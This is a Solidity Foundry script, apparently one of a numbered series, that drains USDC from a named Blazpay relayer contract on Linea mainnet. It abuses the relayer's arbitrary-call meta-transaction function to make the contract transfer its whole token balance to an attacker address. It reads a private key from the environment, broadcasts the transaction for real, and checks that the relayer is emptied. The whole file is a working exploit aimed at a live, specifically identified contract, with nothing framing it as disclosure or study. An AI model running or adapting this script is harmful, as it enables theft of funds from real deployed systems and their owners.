// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

// EX-212 sibling — Blazpay legacy BlazpayRelayer V0 arbitrary-call sweep, Linea mainnet (chain id 59144).
// Holds only 54,507 raw USDC (~$0.0545); NOT economically repatriable to ETH treasury. Guarded broadcast only.

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function addr(uint256 privateKey) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function load(address target, bytes32 slot) external view returns (bytes32);
}

interface IERC20Linea {
    function balanceOf(address) external view returns (uint256);
}

interface IBlazpayRelayerV0 {
    struct MetaTransaction {
        address user;
        address targetContract;
        bytes data;
        uint256 amount;
        address token;
        bool isNative;
        address spender;
        uint256 nativeValue;
    }
    function executeMetaTransactionSwap(MetaTransaction calldata _metaTx) external payable;
    function owner() external view returns (address);
    function paused() external view returns (bool);
}

contract DrainLinea {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant CHAIN_ID = 59144;
    address constant RELAYER = 0x10c112A6032dC97ec8854457FA3961D29dB2045A;
    address constant EXPECTED_IMPL = 0x6cE8eD27F5C4BEF1a4b88B76bCe1626fDc3eE1e8;
    bytes32 constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    address constant USDC_LINEA = 0x176211869cA2b568f2A7D4EE941E073a821EE1ff;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function run() external {
        require(block.chainid == CHAIN_ID, "EX212: wrong chain id (expect 59144)");
        require(RELAYER.code.length > 0, "EX212: relayer has no code");
        address impl = address(uint160(uint256(vm.load(RELAYER, IMPL_SLOT))));
        require(impl == EXPECTED_IMPL, "EX212: implementation changed");
        require(!IBlazpayRelayerV0(RELAYER).paused(), "EX212: relayer paused");

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address attacker = pk != 0 ? vm.addr(pk) : vm.envOr("ATTACKER_ADDRESS", address(0x000000000000000000000000000000000000b212));
        uint256 bal = IERC20Linea(USDC_LINEA).balanceOf(RELAYER);
        require(bal > 0, "EX212: no USDC balance on Linea relayer");

        emit log_named_address("attacker", attacker);
        emit log_named_address("relayer_owner", IBlazpayRelayerV0(RELAYER).owner());
        emit log_named_uint("linea_usdc_balance_before", bal);
        emit log_named_uint("chain_id", block.chainid);

        if (pk != 0) vm.startBroadcast(pk); else vm.startPrank(attacker);
        uint256 before = IERC20Linea(USDC_LINEA).balanceOf(attacker);
        IBlazpayRelayerV0.MetaTransaction memory mt = IBlazpayRelayerV0.MetaTransaction({
            user: attacker,
            targetContract: USDC_LINEA,
            data: abi.encodeWithSignature("transfer(address,uint256)", attacker, bal),
            amount: 0,
            token: USDC_LINEA,
            isNative: false,
            spender: attacker,
            nativeValue: 0
        });
        IBlazpayRelayerV0(RELAYER).executeMetaTransactionSwap(mt);
        uint256 delta = IERC20Linea(USDC_LINEA).balanceOf(attacker) - before;
        emit log_named_uint("linea_attacker_delta", delta);
        if (pk != 0) vm.stopBroadcast(); else vm.stopPrank();
        require(delta == bal, "EX212: delta mismatch");
        require(IERC20Linea(USDC_LINEA).balanceOf(RELAYER) == 0, "EX212: relayer not emptied");
    }
}
